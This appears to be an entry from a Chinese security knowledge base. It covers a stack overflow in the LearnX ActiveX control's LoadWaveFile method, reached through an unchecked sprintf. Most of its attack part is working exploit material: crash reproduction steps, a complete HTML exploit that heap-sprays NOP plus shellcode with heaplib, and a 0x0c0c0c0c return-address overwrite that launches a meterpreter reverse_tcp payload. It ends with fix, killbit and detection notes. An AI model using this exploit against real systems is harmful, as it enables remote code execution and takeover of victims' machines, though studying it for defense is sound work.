---
id: binary-pwn-stack-learnx-loadwavefile-sprintf-stack-overflow-heapspray
title: LearnX 控件 LoadWaveFile 栈溢出：sprintf(&v39, "%s%s", &String, a2) 写穿 0x114 栈缓冲，XP/IE8 无 DEP 用 heaplib 堆喷 0x0c0c0c0c 滑行 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: learnx-loadwavefile-sprintf-stack-overflow-heapspray
tags:
- activex
- ocx
- stack-overflow
- heap-spray
- windows
- ie
- sprintf
- com
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1381
  verified_at: '2026-12-18T21:48:44+08:00'
  notes: 已对照原文及截图09-20核对：LoadWaveFile(ByVal filename As String) As Boolean、IDA 函数表 0x02E6E520/0x02E6E530、strcpy(&v38,a2) 0x514 缓冲、0x02E37FFA 处 sprintf(&v39,aSS_0,&String,a2) 0x114 缓冲、1044 个 A 致 EIP=0x41414141（ECX 同）、512 个 0x0c 覆盖返回地址 0x0c0c0c0c 与 heaplib 堆喷参数均与原文/截图一致；XP+IE8 无 DEP 属原文环境非受影响版本声明，不设 affected_versions。
url: /docs/binary/pwn/stack/binary-pwn-stack-learnx-loadwavefile-sprintf-stack-overflow-heapspray/
draft: false
kb_aliases:
- LearnX LoadWaveFile 栈溢出
- LoadWaveFile sprintf 溢出
- 31F4B58F-5981-488D-94A6-6CA7AC034FAC LoadWaveFile
- LEARNXLib.LearnX LoadWaveFile
- ActiveX LoadWaveFile 堆喷
- 0x0c0c0c0c heap spray ActiveX
---

## 一句话结论

LearnX.ocx（`LEARNXLib.LearnX`，CLSID `31F4B58F-5981-488D-94A6-6CA7AC034FAC`）的 ActiveX 方法 `LoadWaveFile(ByVal filename As String) As Boolean` 在 `if ( a2[1] == 58 || (sprintf(&v39, "%s%s", &String, a2), (v11 = fopen(&v39, "rb")) == 0) )` 里把网页传入的字符串 `a2` 用 `sprintf` 拼进 0x114 字节栈缓冲（`&v39`），无长度校验 → 栈溢出；1044 个 `A` 可致 EIP=0x41414141，512 个 0x0c 字节可把返回地址覆盖成 0x0c0c0c0c；XP + IE8 无 DEP，用 heaplib.js 堆喷 500 块 nop+shellcode 后走 0x0c0c0c0c 滑板执行 shellcode（原文 exp 为 meterpreter reverse_tcp）。

## 原理

- **接口发现**：COMRaider 打开 `C:\Program Files\Pattek\LearnX\LearnX.ocx` 后，方法树里 `LoadWaveFile ( ByVal filename As String ) As Boolean`，可右键 `Fuzz member` 生成样本或 `Test Exploit in IE`（COMRaider 监听 1325 端口，样本 `http://127.0.0.1:1325/test.html`，里面是 `<object classid='clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC' id='target'>` + `arg1=String(1044,"A")` 的 VBScript）。
- **函数定位**：IDA 搜 `"LoadWaveFile"` 字符串交叉引用，在 `.rdata` 的函数表里找到每项结构 `struct item { char* function_name; char dummy[0xc]; void* function_ptr; }`：0x02E6E520 是函数名指针（`dd offset aLoadWavefile ; "LoadWaveFile"`），0x02E6E530 是对应的函数地址（`dd offset LoadWaveFile`）。函数签名 `int __thiscall LoadWaveFile(char *this, char *a2)`，`a2` 即页面传入的字符串。
- **第一处拷贝没打穿返回地址**：`strcpy(&v38, a2)` 的 `&v38` 是栈上 `var_514`（0x514 = 1300 字节），1044 字节输入够不到返回地址（其后 `strstr(&v38, "http") == &v38` 还会走下载分支）。
- **真正的溢出点**（原文下断定位到 0x02E37FFA 处的 `sprintf`）：
  ```c
  if ( !v11 )                                  // 文件打开失败
  {
      if ( a2[1] == 58 || (sprintf(&v39, "%s%s", &String, a2), (v11 = fopen(&v39, "rb")) == 0) ) // sprintf 栈溢出
      {
          nop_func(aCannotOpenWave);
          return 0;
      }
  }
  ```
  目的缓冲 `&v39` 只有 0x114（276）字节，格式串 `"%s%s"` 把 `&String` 和整个 `a2` 拼进去，没有长度限制。注意短路条件 `a2[1] == 58`（`':'`）：输入第 2 个字符是冒号会直接走失败分支、不经过 `sprintf`，所以 payload 第 2 字节不能是 0x3a。
- **复现**：`while (buf.length < 1044) buf += 'A'; target.LoadWaveFile(buf);` → 调试器（x64dbg 32 位附加到 SysFader 进程）中断两次后 EIP=0x41414141（ECX 也是 0x41414141）。
- **利用（XP + IE8，无 DEP → 堆喷 + shellcode）**：
  - `var code = unescape("…")`：`msfvenom -p windows/meterpreter/reverse_tcp lhost=<lhost> lport=4444 -f js_le` 的 `%u` 编码 shellcode；
  - `nops = unescape("%u9090%u9090")` 复制到 0x1000；`shellcode = nops.substring(0, 0x800 - code.length) + code`；`while (shellcode.length < 0x40000) shellcode += shellcode;`；`block = shellcode.substring(2, 0x40000 - 0x21)`；`new heapLib.ie(0x10000)` 后 `heap_obj.alloc(block)` 500 次，把 0x0c0c0c0c 一带铺满 nop+shellcode；
  - 然后 `var buf = ''; while (buf.length < 512) buf += unescape("%0c%0c%0c%0c"); target.LoadWaveFile(buf);` —— 512 个 0x0c 字符覆盖返回地址为 0x0c0c0c0c，落到堆喷的 nop 滑板 → shellcode 执行。
- **环境细节**：堆喷页面不能 `file://` 直接打开，要自己起 HTTP 让 IE 请求；IE 自带异常处理，普通打开不易看到崩溃，需 `alert("wait to attach")` 暂停后 attach 调试器。

## 触发条件

- Windows XP + IE8（原文测试环境，无 DEP）；装有 LearnX 控件（CLSID `31F4B58F-5981-488D-94A6-6CA7AC034FAC`）。
- 页面可调 `target.LoadWaveFile(str)`；输入第 2 个字节不能是 `':'`。
- 堆喷 + 返回地址覆盖依赖 32 位地址空间布局，堆喷块要能覆盖 0x0c0c0c0c。

## 利用步骤

1. 分析：COMRaider 打开 LearnX.ocx → 选 `LoadWaveFile` 右键 `Fuzz member`（生成 17 个 fuzz 文件，结果为 Timeout）→ 或直接 `Test Exploit in IE` 取生成样本（`arg1=String(1044,"A")`）。
2. 复现 + 调试：页面加 `alert("wait to attach")` 暂停 → x64dbg（32 位）点「附加」，选 **SysFader** 进程（ActiveX 控件加载在这个进程里，不是下面 tab 的 iexplore）→ 确定后 F9 两次，看到 EIP=0x41414141。
3. 源码定位：IDA 搜 `LoadWaveFile` 字符串 → 0x02E6E520 函数表项 → 0x02E6E530 函数 → 看到 `strcpy(&v38,a2)`（var_514=0x514，1044 未到返回地址）与 0x02E37FFA 的 `sprintf(&v39,"%s%s",&String,a2)`（`&v39` 缓冲 0x114）→ 确定真正溢出点。
4. 利用：写 HTML 先引 `heaplib.js`，按“原理”里的参数堆喷 500 块 nop+shellcode；再 `<object classid=...>` 后 `target.LoadWaveFile(buf)`（512 个 0x0c 字符）。用 HTTP（如 `python -m SimpleHTTPServer`）托管页面，msf handler 起 `windows/meterpreter/reverse_tcp` 监听。
5. IE 打开页面 → 返回地址被写成 0x0c0c0c0c → 跳进堆喷滑板执行 shellcode（原文 payload 为 meterpreter reverse_tcp）。

## PoC

复现（1044 个 A，配合 `alert` 挂调试器）：

```html
<html>
Test Exploit page
<object classid='clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC' id='target' ></object>
<script>
var buf = '';
while (buf.length < 1044){ buf += 'A'; }
alert("wait to attach");
target.LoadWaveFile(buf);
</script>
</html>
```

完整 exp（`unescape(...)` 里是 msfvenom `-f js_le` 输出，原文为一长串 `%u` 转义，此处省略）：

```html
<html>
<script src="heaplib.js"></script>
<script language='javascript'>
    var heap_obj = new heapLib.ie(0x10000);
    // msfvenom -p windows/meterpreter/reverse_tcp lhost=<lhost> lport=4444 -f js_le
    var code = unescape("<js_le shellcode>");
    var nops = unescape("%u9090%u9090");
    while (nops.length < 0x1000) nops += nops;
    var shellcode = nops.substring(0, 0x800 - code.length) + code;
    while (shellcode.length < 0x40000) shellcode += shellcode;
    var block = shellcode.substring(2, 0x40000 - 0x21);
    for (var i = 0; i < 500; i++) { heap_obj.alloc(block); }
    alert("Spray done");
</script>

<object classid='clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC' id='target' ></object>

<script>
    var buf = '';
    while (buf.length < 512){ buf += unescape("%0c%0c%0c%0c"); }
    alert(target);
    target.LoadWaveFile(buf);
</script>
</html>
```

## 变体与关联

- 同控件其他接口：[[pentest-initial-access-activex-rundoscommand-method-command-exec]]（RunDosCommand 直接命令执行）、[[binary-pwn-stack-learnx-savemp3-sprintf-stack-overflow]]（SaveMp3 同样 sprintf 栈溢出）、[[binary-pwn-learnx-cmpgetwordscore-index-oob-read-leak]]（CMPGetWordScore 越界读）。
- 同类 ActiveX 栈溢出 + 堆喷：[[binary-pwn-stack-win32-activex-autopic-seh-heapspray-0d0d0d0d]]（SEH 覆盖 0x0d0d0d0d）、[[binary-pwn-stack-cve-2008-0015-msvidctl-andbuff-readfile-seh-heapspray]]（0x0c0c0c0c 堆喷）、[[binary-pwn-stack-cve-2012-0158-mscomctl-cobj-load-listview-overflow]]、[[binary-pwn-browser-ie-ms06-055-vml-vgx-shadetype-text-stack-overflow-heapspray-0c0c0c0c]]。
- 调试：[[code-analysis-dynamic-debugging-activex-oleaut32-dispcallfunc]] 是另一种定位 ActiveX 方法入口的方式（OLEAUT32!DispCallFunc 下断）；本节原文用 alert 暂停 + x64dbg 附加 SysFader。
- 变体：同函数 `strcpy(&v38,a2)` 的 0x514 缓冲更长输入下是第二溢出点；`strstr(&v38,"http")==&v38` 分支说明该接口还有 http 下载行为（原文未展开）。
- 边界：原文仅在 XP+IE8（无 DEP）验证；有 DEP/ASLR 时需另找绕过。

## 检测与防御

- 修复：`sprintf(&v39,"%s%s",&String,a2)` 改 `snprintf` 并限制 a2 长度；对“文件名”参数做白名单/长度校验；不要用 sprintf 拼栈缓冲。
- 防御：不用该控件的机器不安装/注册；已装的注销 LearnX.ocx 或给 CLSID 打 Killbit；IE 对不受信站点禁用 ActiveX。
- 检测：HTML 中出现 `clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC` + `LoadWaveFile`、`heaplib`/`heapLib.ie`、`unescape("%0c%0c%0c%0c")`；`iexplore`/SysFader 进程中大量堆分配与异常；WAF 告警。
